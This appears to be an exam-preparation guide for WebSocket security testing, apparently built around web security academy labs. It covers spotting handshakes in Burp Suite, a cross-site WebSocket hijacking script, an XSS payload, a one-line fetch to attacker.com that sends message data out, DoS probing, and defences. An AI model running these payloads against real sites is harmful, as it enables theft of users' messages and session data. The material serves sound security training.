
# 🌐 WebSocket Exam Preparation

## 🗂️ Checklist for WebSocket Testing

### 1️⃣ Identifying WebSocket Connections
#### 🛠️ Steps
1. **Intercept Handshake Requests**:
   - Use Burp Suite Proxy and search for `101 Switching Protocols` in HTTP history.
2. **Analyze Headers**:
   - Look for `Upgrade: websocket` and `Connection: Upgrade`.
3. **Inspect WebSocket Messages**:
   - Switch to WebSocket History in Burp Suite to observe message exchanges.

---

### 2️⃣ Exploiting WebSocket Message Manipulation
#### 🛠️ Steps
1. **Intercept Messages**:
   - Enable WebSocket interception in Burp Suite.
2. **Modify Payloads**:
   - Inject payloads into intercepted messages (e.g., `<img src=1 onerror=alert(1)>`).
3. **Forward Modified Messages**:
   - Observe the impact of the payload in the application (e.g., triggering XSS).

---

### 3️⃣ Cross-Site WebSocket Hijacking
#### 🛠️ Steps
1. **Craft Malicious JavaScript**:
   - Use the following payload to hijack WebSocket connections:
     ```javascript
     <script>
       var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
       ws.onopen = function() {
           ws.send('READY');
       };
       ws.onmessage = function(event) {
           fetch('https://YOUR-COLLABORATOR-ID', {
               method: 'POST',
               mode: 'no-cors',
               body: event.data
           });
       };
     </script>
     ```
2. **Deploy the Exploit**:
   - Host the script on an exploit server and send it to the victim.
3. **Verify Exfiltration**:
   - Use Burp Collaborator to confirm data retrieval.

---

### 4️⃣ Common Vulnerabilities
#### 🛠️ Test For
- **Authentication Bypass**:
   - Check if WebSocket messages are validated using tokens or cookies.
- **Rate Limiting**:
   - Send excessive messages to identify potential DoS vulnerabilities.
- **Input Validation**:
   - Inject malicious payloads into WebSocket messages to test for XSS or RCE.

---

## 🌐 Mind Map for WebSocket Vulnerabilities

### Central Node: WebSocket Exploitation
- **Key Vulnerabilities**:
  - No CSRF protection in WebSocket handshakes.
  - SameSite=None cookies allowing cross-origin access.
  - Lack of input validation for WebSocket messages.
- **Attack Techniques**:
  - Cross-Site WebSocket Hijacking.
  - Message Manipulation (XSS, RCE).
  - DoS via excessive connections or messages.
- **Impact**:
  - Data Exfiltration.
  - Unauthorized Actions.
  - Service Disruption.
- **Tools**:
  - Burp Suite (Proxy, Repeater, WebSocket History).
  - Browser Developer Tools (Inspect network traffic).

---

## 📌 Key Highlights and Techniques

### Exploitation Examples
- **XSS Payload**:
  ```html
  <img src=1 onerror=alert(1)>
  ```
- **Data Exfiltration Payload**:
  ```javascript
  fetch('https://attacker.com', { method: 'POST', body: event.data });
  ```

### Defensive Measures
- **CSRF Tokens**:
  - Implement tokens for WebSocket connections.
- **Origin Check**:
  - Validate the `Origin` header during handshakes.
- **Secure Cookies**:
  - Use `HttpOnly` and `Secure` attributes.
- **Rate Limiting**:
  - Prevent excessive WebSocket connections or messages.

### Tools for Testing
- **Burp Suite**:
  - Intercept WebSocket traffic and manipulate messages.
- **Collaborator**:
  - Detect out-of-band interactions.

---

## ✅ Best Practices for Exam Success
1. **Understand WebSocket Behavior**:
   - Familiarize yourself with handshake processes and message formats.
2. **Prepare Payloads**:
   - Maintain a library of payloads for testing message manipulation and hijacking.
3. **Leverage Tools**:
   - Use Burp Suite and Collaborator effectively for testing and validation.
4. **Document Findings**:
   - Capture evidence of vulnerabilities and payload impacts for reporting.

---
